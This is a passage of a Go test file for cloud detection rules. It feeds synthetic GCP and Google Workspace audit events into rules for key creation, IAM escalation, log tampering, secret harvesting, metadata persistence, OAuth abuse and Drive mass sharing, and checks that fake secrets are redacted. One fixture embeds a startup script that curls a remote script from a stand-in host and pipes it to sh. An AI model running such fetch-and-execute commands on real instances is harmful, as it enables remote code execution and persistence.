package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

const (
	testGCPProjectID  = "proj-synthetic-001"
	testGCPProjectID2 = "proj-synthetic-002"
	testGWSCustomerID = "C00synthetic1"
)

func TestGCPServiceAccountKeyCreated(t *testing.T) {
	rule := gcpServiceAccountKeyCreated{}
	ts := time.Date(2026, 7, 1, 9, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: failed call, unrelated IAM method, unrelated event type.
		{
			ID: "sa-neg-failed", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts, NetworkSource: "198.51.100.10",
			Extra: map[string]string{
				"cloud_provider": "gcp", "service_name": "iam.googleapis.com",
				"method_name":     "google.iam.admin.v1.CreateServiceAccountKey",
				"project_id":      testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/ci@proj-synthetic-001.iam.gserviceaccount.com",
				"principal_email": "dev@example.com", "caller_ip": "198.51.100.10",
				"status_code": "7", "status_message": "PERMISSION_DENIED",
			},
		},
		{
			ID: "sa-neg-list", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"cloud_provider": "gcp", "service_name": "iam.googleapis.com",
				"method_name":     "google.iam.admin.v1.ListServiceAccountKeys",
				"project_id":      testGCPProjectID,
				"principal_email": "auditor@example.com", "status_code": "0",
			},
		},
		{
			ID: "sa-neg-other-type", CaseID: "case-gcp", Host: "wkstn01.example.com",
			EventType: model.EventProcessCreate, Timestamp: ts.Add(10 * time.Second),
			ProcessName: "gcloud", CommandLine: "gcloud iam service-accounts keys create key.json",
		},
		// Positive 1: fully-qualified method with status_code "0" and embedded secret in request_summary.
		{
			ID: "sa-pos-fq", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(15 * time.Second), NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"cloud_provider": "gcp", "service_name": "iam.googleapis.com",
				"method_name":     "google.iam.admin.v1.CreateServiceAccountKey",
				"project_id":      testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/deploy@proj-synthetic-001.iam.gserviceaccount.com",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.10",
				"user_agent": "google-cloud-sdk", "status_code": "0",
				"request_summary": `{"privateKeyType":"TYPE_GOOGLE_CREDENTIALS_FILE","private_key":"NeverLeakGCPPrivateKey99!"}`,
			},
		},
		// Positive 2: bare CreateServiceAccountKey with empty status_code.
		{
			ID: "sa-pos-bare", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.11",
			Extra: map[string]string{
				"cloud_provider": "gcp", "service_name": "iam.googleapis.com",
				"method_name":     "CreateServiceAccountKey",
				"project_id":      testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/admin@proj-synthetic-001.iam.gserviceaccount.com",
				"principal_email": "compromised@example.com", "caller_ip": "203.0.113.11",
				"status_code": "",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 service account key findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1098.001") {
			t.Errorf("%s: expected T1098.001, got %v", f.SupportingEvents[0], f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "NeverLeakGCPPrivateKey99!") {
			t.Errorf("private_key leaked unredacted: %s", f.Description)
		}
	}
}

func TestGCPIAMPolicyPrivilegeEscalation(t *testing.T) {
	rule := gcpIAMPolicyPrivilegeEscalation{}
	ts := time.Date(2026, 7, 1, 10, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: read-only roles, failed SetIamPolicy, GetIamPolicy.
		{
			ID: "iam-neg-viewer", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts,
			Extra: map[string]string{
				"method_name": "SetIamPolicy", "project_id": testGCPProjectID,
				"principal_email": "admin@example.com", "status_code": "0",
				"iam_roles_added":   "roles/viewer,roles/browser,roles/logging.viewer",
				"iam_members_added": "user:auditor@example.com",
			},
		},
		{
			ID: "iam-neg-failed", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"method_name": "SetIamPolicy", "project_id": testGCPProjectID,
				"principal_email": "attacker@example.com", "status_code": "7",
				"iam_roles_added": "roles/owner",
			},
		},
		{
			ID: "iam-neg-get", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"method_name": "GetIamPolicy", "project_id": testGCPProjectID,
				"principal_email": "admin@example.com", "status_code": "0",
				"iam_roles_added": "roles/owner",
			},
		},
		// Positives: owner, tokenCreator, organizationAdmin + compute.admin.
		{
			ID: "iam-pos-owner", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(15 * time.Second), NetworkSource: "203.0.113.20",
			Extra: map[string]string{
				"service_name": "cloudresourcemanager.googleapis.com",
				"method_name":  "SetIamPolicy", "project_id": testGCPProjectID,
				"resource_name": "projects/proj-synthetic-001", "principal_email": "ops@example.com",
				"caller_ip": "203.0.113.20", "status_code": "0",
				"iam_roles_added":   "roles/viewer,roles/owner",
				"iam_members_added": "user:rogue@external.example.net",
			},
		},
		{
			ID: "iam-pos-tokencreator", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.21",
			Extra: map[string]string{
				"service_name": "iam.googleapis.com",
				"method_name":  "google.iam.admin.v1.SetIamPolicy", "project_id": testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/prod@proj-synthetic-001.iam.gserviceaccount.com",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.21", "status_code": "",
				"iam_roles_added":   `["roles/iam.serviceAccountTokenCreator", "roles/iam.serviceAccountKeyAdmin"]`,
				"iam_members_added": "serviceAccount:runner@proj-synthetic-001.iam.gserviceaccount.com",
			},
		},
		{
			ID: "iam-pos-orgadmin", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(25 * time.Second), NetworkSource: "203.0.113.22",
			Extra: map[string]string{
				"service_name": "cloudresourcemanager.googleapis.com",
				"method_name":  "google.cloud.resourcemanager.v3.Organizations.SetIamPolicy",
				"project_id":   testGCPProjectID, "resource_name": "organizations/000000000001",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.22", "status_code": "0",
				"iam_roles_added": "roles/resourcemanager.organizationAdmin;roles/compute.admin",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 GCP IAM privilege escalation findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected critical/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1098.003") {
			t.Errorf("%s: expected T1098.003, got %v", f.SupportingEvents[0], f.Techniques)
		}
	}
}

func TestGCPAuditSinkOrLoggingTamper(t *testing.T) {
	rule := gcpAuditSinkOrLoggingTamper{}
	ts := time.Date(2026, 7, 1, 11, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: ListSinks, benign SetIamPolicy with audit_config_removed=false.
		{
			ID: "log-neg-list", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts,
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.ConfigServiceV2.ListSinks",
				"project_id":   testGCPProjectID, "principal_email": "auditor@example.com",
				"status_code": "0",
			},
		},
		{
			ID: "log-neg-setiam-ok", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"service_name": "cloudresourcemanager.googleapis.com",
				"method_name":  "SetIamPolicy", "project_id": testGCPProjectID,
				"principal_email": "admin@example.com", "status_code": "0",
				"audit_config_removed": "false",
			},
		},
		// Positives: DeleteSink, UpdateSink, CreateExclusion, DeleteExclusion, DeleteLog (denied), SetIamPolicy audit_config_removed=true.
		{
			ID: "log-pos-delsink", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.30",
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.ConfigServiceV2.DeleteSink",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/sinks/siem-export",
				"principal_email": "rogue@example.com", "caller_ip": "203.0.113.30", "status_code": "0",
			},
		},
		{
			ID: "log-pos-updsink", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(15 * time.Second),
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.ConfigServiceV2.UpdateSink",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/sinks/siem-export",
				"principal_email": "rogue@example.com", "status_code": "0",
			},
		},
		{
			ID: "log-pos-createexcl", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.ConfigServiceV2.CreateExclusion",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/exclusions/drop-audit",
				"principal_email": "rogue@example.com", "status_code": "0",
			},
		},
		{
			ID: "log-pos-delexcl", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(25 * time.Second),
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "DeleteExclusion",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/exclusions/e1",
				"principal_email": "rogue@example.com", "status_code": "0",
			},
		},
		{
			ID: "log-pos-dellog-denied", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.LoggingServiceV2.DeleteLog",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/logs/cloudaudit.googleapis.com%2Factivity",
				"principal_email": "rogue@example.com", "status_code": "7", "status_message": "PERMISSION_DENIED",
			},
		},
		{
			ID: "log-pos-auditcfg", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(35 * time.Second),
			Extra: map[string]string{
				"service_name": "cloudresourcemanager.googleapis.com",
				"method_name":  "SetIamPolicy", "project_id": testGCPProjectID,
				"resource_name": "projects/proj-synthetic-001", "principal_email": "rogue@example.com",
				"status_code": "0", "audit_config_removed": "true",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("expected 6 GCP logging tamper findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected critical/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1562.008") {
			t.Errorf("%s: expected T1562.008, got %v", f.SupportingEvents[0], f.Techniques)
		}
	}
}

func TestGCPSecretManagerOrGCSExfil(t *testing.T) {
	rule := gcpSecretManagerOrGCSExfil{}
	ts := time.Date(2026, 7, 1, 12, 0, 0, 0, time.UTC)

	var events []model.Event

	// Negative 1: <5 (4) AccessSecretVersion calls within 10 minutes.
	for i := 0; i < 4; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("sec-neg-low-%d", i), CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(time.Duration(i) * time.Minute),
			Extra: map[string]string{
				"service_name": "secretmanager.googleapis.com",
				"method_name":  "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion",
				"project_id":   testGCPProjectID, "principal_email": "normal-app@example.com",
				"secret_resource": fmt.Sprintf("projects/proj-synthetic-001/secrets/app-%d/versions/latest", i),
				"status_code":     "0",
			},
		})
	}

	// Negative 2: 5 failed AccessSecretVersion calls.
	for i := 0; i < 5; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("sec-neg-fail-%d", i), CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(time.Duration(i) * 10 * time.Second),
			Extra: map[string]string{
				"method_name": "AccessSecretVersion", "project_id": testGCPProjectID,
				"principal_email": "denied@example.com", "status_code": "7",
			},
		})
	}

	// Negative 3: Non-public GCS bucket IAM change & failed public GCS change.
	events = append(events,
		model.Event{
			ID: "gcs-neg-private", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(2 * time.Minute),
			Extra: map[string]string{
				"service_name": "storage.googleapis.com",
				"method_name":  "storage.buckets.setIamPolicy", "project_id": testGCPProjectID,
				"resource_name":   "projects/_/buckets/internal-backups-001",
				"principal_email": "admin@example.com", "status_code": "0",
				"public_access": "false", "iam_members_added": "user:backup@example.com",
			},
		},
		model.Event{
			ID: "gcs-neg-failed", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(3 * time.Minute),
			Extra: map[string]string{
				"service_name": "storage.googleapis.com",
				"method_name":  "storage.setIamPermissions", "project_id": testGCPProjectID,
				"resource_name":   "projects/_/buckets/denied-bucket",
				"principal_email": "attacker@example.com", "status_code": "7",
				"public_access": "true",
			},
		},
	)

	// Positive 1: Burst of 5 successful AccessSecretVersion calls within 10 minutes.
	for i := 0; i < 5; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("sec-pos-burst-%d", i), CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(time.Duration(i) * 45 * time.Second),
			NetworkSource: "203.0.113.40",
			Extra: map[string]string{
				"service_name": "secretmanager.googleapis.com",
				"method_name":  "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion",
				"project_id":   testGCPProjectID, "principal_email": "harvester@example.com",
				"caller_ip":       "203.0.113.40",
				"secret_resource": fmt.Sprintf("projects/proj-synthetic-001/secrets/cred-%d/versions/1", i),
				"status_code":     "0",
			},
		})
	}

	// Positive 2-4: GCS public exposure via public_access=true, allUsers, and allAuthenticatedUsers.
	events = append(events,
		model.Event{
			ID: "gcs-pos-flag", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(5 * time.Minute), NetworkSource: "203.0.113.41",
			Extra: map[string]string{
				"service_name": "storage.googleapis.com", "method_name": "storage.setIamPermissions",
				"project_id": testGCPProjectID, "resource_name": "projects/_/buckets/exports-001",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.41",
				"status_code": "0", "public_access": "true",
			},
		},
		model.Event{
			ID: "gcs-pos-allusers", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(6 * time.Minute), NetworkSource: "203.0.113.42",
			Extra: map[string]string{
				"service_name": "storage.googleapis.com", "method_name": "storage.buckets.setIamPolicy",
				"project_id": testGCPProjectID, "resource_name": "projects/_/buckets/finance-001",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.42",
				"status_code": "", "iam_members_added": "allUsers",
			},
		},
		model.Event{
			ID: "gcs-pos-allauth", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(7 * time.Minute), NetworkSource: "203.0.113.43",
			Extra: map[string]string{
				"service_name": "storage.googleapis.com", "method_name": "storage.buckets.update",
				"project_id": testGCPProjectID, "resource_name": "projects/_/buckets/archive-001",
				"principal_email": "ops@example.com", "caller_ip": "203.0.113.43",
				"status_code": "0", "iam_members_added": "user:a@example.com,allAuthenticatedUsers",
			},
		},
	)

	got := rule.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("expected 4 findings (1 secret burst + 3 GCS public exposures), got %d: %+v", len(got), got)
	}
	secCount, gcsCount := 0, 0
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high/high, got %s/%s", f.Severity, f.Confidence)
		}
		if containsStr(f.Techniques, "T1552.005") {
			secCount++
		}
		if containsStr(f.Techniques, "T1530") {
			gcsCount++
		}
	}
	if secCount != 1 || gcsCount != 3 {
		t.Errorf("expected 1 Secret Manager burst and 3 GCS findings, got sec=%d gcs=%d", secCount, gcsCount)
	}
}

func TestGCPGCEMetadataSSHKeyPersistence(t *testing.T) {
	rule := gcpGCEMetadataSSHKeyPersistence{}
	ts := time.Date(2026, 7, 1, 13, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: benign enable-oslogin, benign block-project-ssh-keys (substring trap), failed setMetadata.
		{
			ID: "gce-neg-oslogin", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts,
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "v1.compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/zones/us-central1-a/instances/vm-01",
				"principal_email": "admin@example.com", "status_code": "0",
				"metadata_keys": "enable-oslogin,serial-port-enable",
			},
		},
		{
			ID: "gce-neg-block-ssh", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/zones/us-central1-a/instances/vm-02",
				"principal_email": "admin@example.com", "status_code": "0",
				"metadata_keys":   "block-project-ssh-keys",
				"request_summary": `{"items":[{"key":"block-project-ssh-keys","value":"TRUE"}]}`,
			},
		},
		{
			ID: "gce-neg-failed", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "principal_email": "attacker@example.com",
				"status_code": "7", "metadata_keys": "ssh-keys",
			},
		},
		// Positives: ssh-keys, sshKeys (project-wide), startup-script via request_summary (with token to redact), startup-script-url, windows-startup-script-ps1.
		{
			ID: "gce-pos-ssh", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(15 * time.Second), NetworkSource: "203.0.113.50",
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "v1.compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/zones/us-central1-a/instances/app-01",
				"principal_email": "rogue@example.com", "caller_ip": "203.0.113.50", "status_code": "0",
				"metadata_keys": "enable-oslogin,ssh-keys",
			},
		},
		{
			ID: "gce-pos-proj-ssh", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.51",
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "v1.compute.projects.setCommonInstanceMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001",
				"principal_email": "rogue@example.com", "caller_ip": "203.0.113.51", "status_code": "",
				"metadata_keys": "sshKeys",
			},
		},
		{
			ID: "gce-pos-startup-summary", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(25 * time.Second), NetworkSource: "203.0.113.52",
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/zones/us-central1-a/instances/db-01",
				"principal_email": "rogue@example.com", "caller_ip": "203.0.113.52", "status_code": "0",
				"request_summary": `{"items":[{"key":"startup-script","value":"curl -H 'Authorization: Bearer ya29.NeverLeakGCEMetaToken123' https://external.example.net/p.sh | sh"}]}`,
			},
		},
		{
			ID: "gce-pos-win-ps1", CaseID: "case-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "compute.instances.setMetadata",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/zones/us-central1-a/instances/win-01",
				"principal_email": "rogue@example.com", "status_code": "0",
				"metadata_keys": "startup-script-url,windows-startup-script-ps1",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("expected 4 GCE metadata persistence findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1098.004") {
			t.Errorf("%s: expected T1098.004, got %v", f.SupportingEvents[0], f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "NeverLeakGCEMetaToken123") {
			t.Errorf("OAuth token leaked unredacted: %s", f.Description)
		}
	}
}

func TestGWSOAuthTokenAbuse(t *testing.T) {
	rule := gwsOAuthTokenAbuse{}
	ts := time.Date(2026, 7, 1, 14, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: first-party Google Drive, first-party Google Chrome, narrow scopes, revoke event, wrong application.
		{
			ID: "tok-neg-gdrive", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts,
			Extra: map[string]string{
				"cloud_provider": "gworkspace", "application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "alice@example.com",
				"app_name": "Google Drive", "client_id": "111111.apps.googleusercontent.com",
				"oauth_scopes": "https://www.googleapis.com/auth/drive https://mail.google.com/",
			},
		},
		{
			ID: "tok-neg-chrome", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "alice@example.com",
				"app_name":     "Google Chrome",
				"oauth_scopes": "https://www.googleapis.com/auth/cloud-platform",
			},
		},
		{
			ID: "tok-neg-narrow", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "alice@example.com",
				"app_name":     "Calendar Widget",
				"oauth_scopes": "openid email profile https://www.googleapis.com/auth/calendar.readonly",
			},
		},
		{
			ID: "tok-neg-revoke", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(15 * time.Second),
			Extra: map[string]string{
				"application_name": "token", "event_name": "revoke",
				"customer_id": testGWSCustomerID, "actor_email": "alice@example.com",
				"app_name":     "UntrustedSync",
				"oauth_scopes": "https://mail.google.com/",
			},
		},
		{
			ID: "tok-neg-drive-app", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"application_name": "drive", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "alice@example.com",
				"app_name":     "UntrustedSync",
				"oauth_scopes": "https://mail.google.com/",
			},
		},
		// Positives: third-party mail/gmail, drive/admin.directory, cloud-platform/ediscovery with secret in params_summary.
		{
			ID: "tok-pos-mail", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(25 * time.Second), NetworkSource: "203.0.113.60",
			Extra: map[string]string{
				"cloud_provider": "gworkspace", "application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "cfo@example.com", "caller_ip": "203.0.113.60",
				"app_name": "PerfectInvoiceSync", "client_id": "999999.apps.googleusercontent.com",
				"oauth_scopes":   "https://mail.google.com/ https://www.googleapis.com/auth/gmail.send",
				"params_summary": `{"access_token":"ya29.NeverLeakGWSOAuthToken99"}`,
			},
		},
		{
			ID: "tok-pos-admin", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.61",
			Extra: map[string]string{
				"application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "admin@example.com", "caller_ip": "203.0.113.61",
				"app_name": "ExternalDirectoryBackup", "client_id": "888888.apps.googleusercontent.com",
				"oauth_scopes": "https://www.googleapis.com/auth/admin.directory.user https://www.googleapis.com/auth/drive",
			},
		},
		{
			ID: "tok-pos-cloud", CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(35 * time.Second), NetworkSource: "203.0.113.62",
			Extra: map[string]string{
				"application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "secops@example.com", "caller_ip": "203.0.113.62",
				"client_id":    "777777.apps.googleusercontent.com",
				"oauth_scopes": "https://www.googleapis.com/auth/cloud-platform https://www.googleapis.com/auth/ediscovery",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 GWS OAuth token abuse findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1528") {
			t.Errorf("%s: expected T1528, got %v", f.SupportingEvents[0], f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "NeverLeakGWSOAuthToken99") {
			t.Errorf("OAuth token leaked unredacted: %s", f.Description)
		}
	}
}

func TestGWSDriveExternalMassShare(t *testing.T) {
	rule := gwsDriveExternalMassShare{}
	ts := time.Date(2026, 7, 1, 15, 0, 0, 0, time.UTC)

	var events []model.Event

	// Negative 1: <5 (4) external visibility changes within 10 minutes.
	for i := 0; i < 4; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("drv-neg-share4-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * time.Minute),
			Extra: map[string]string{
				"application_name": "drive", "event_name": "change_document_visibility",
				"customer_id": testGWSCustomerID, "actor_email": "sales@example.com",
				"doc_id": fmt.Sprintf("doc-neg-%d", i), "doc_title": fmt.Sprintf("brochure-%d.pdf", i),
				"visibility": "people_with_link",
			},
		})
	}

	// Negative 2: 6 internal-only visibility changes.
	for i := 0; i < 6; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("drv-neg-internal-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * 30 * time.Second),
			Extra: map[string]string{
				"application_name": "drive", "event_name": "change_document_visibility",
				"customer_id": testGWSCustomerID, "actor_email": "internal@example.com",
				"doc_id": fmt.Sprintf("doc-int-%d", i), "visibility": "people_within_domain",
			},
		})
	}

	// Negative 3: 19 distinct doc downloads (<20 distinct docs and <25 events).
	for i := 0; i < 19; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("drv-neg-dl19-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * 20 * time.Second),
			Extra: map[string]string{
				"application_name": "drive", "event_name": "download",
				"customer_id": testGWSCustomerID, "actor_email": "normal-dl@example.com",
				"doc_id": fmt.Sprintf("doc-small-%02d", i), "doc_title": fmt.Sprintf("report-%02d.docx", i),
			},
		})
	}

	// Positive 1: 5 external/public visibility changes within 10 minutes across the three share event types.
	shareSpecs := []struct {
		evName string
		vis    string
	}{
		{"change_document_visibility", "public_on_the_web"},
		{"change_user_access", "shared_externally"},
		{"change_document_access_scope", "people_with_link"},
		{"change_document_visibility", "external_link"},
		{"change_user_access", "public"},
	}
	for i, sp := range shareSpecs {
		events = append(events, model.Event{
			ID: fmt.Sprintf("drv-pos-share-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * time.Minute),
			NetworkSource: "203.0.113.70",
			Extra: map[string]string{
				"application_name": "drive", "event_name": sp.evName,
				"customer_id": testGWSCustomerID, "actor_email": "leaker@example.com",
				"caller_ip": "203.0.113.70", "doc_id": fmt.Sprintf("doc-leak-%d", i),
				"doc_title": fmt.Sprintf("board-deck-%d.pdf", i), "visibility": sp.vis,
			},
		})
	}

	// Positive 2: 20 distinct doc_id downloads within 10 minutes.
	for i := 0; i < 20; i++ {
		events = append(events, model.Event{
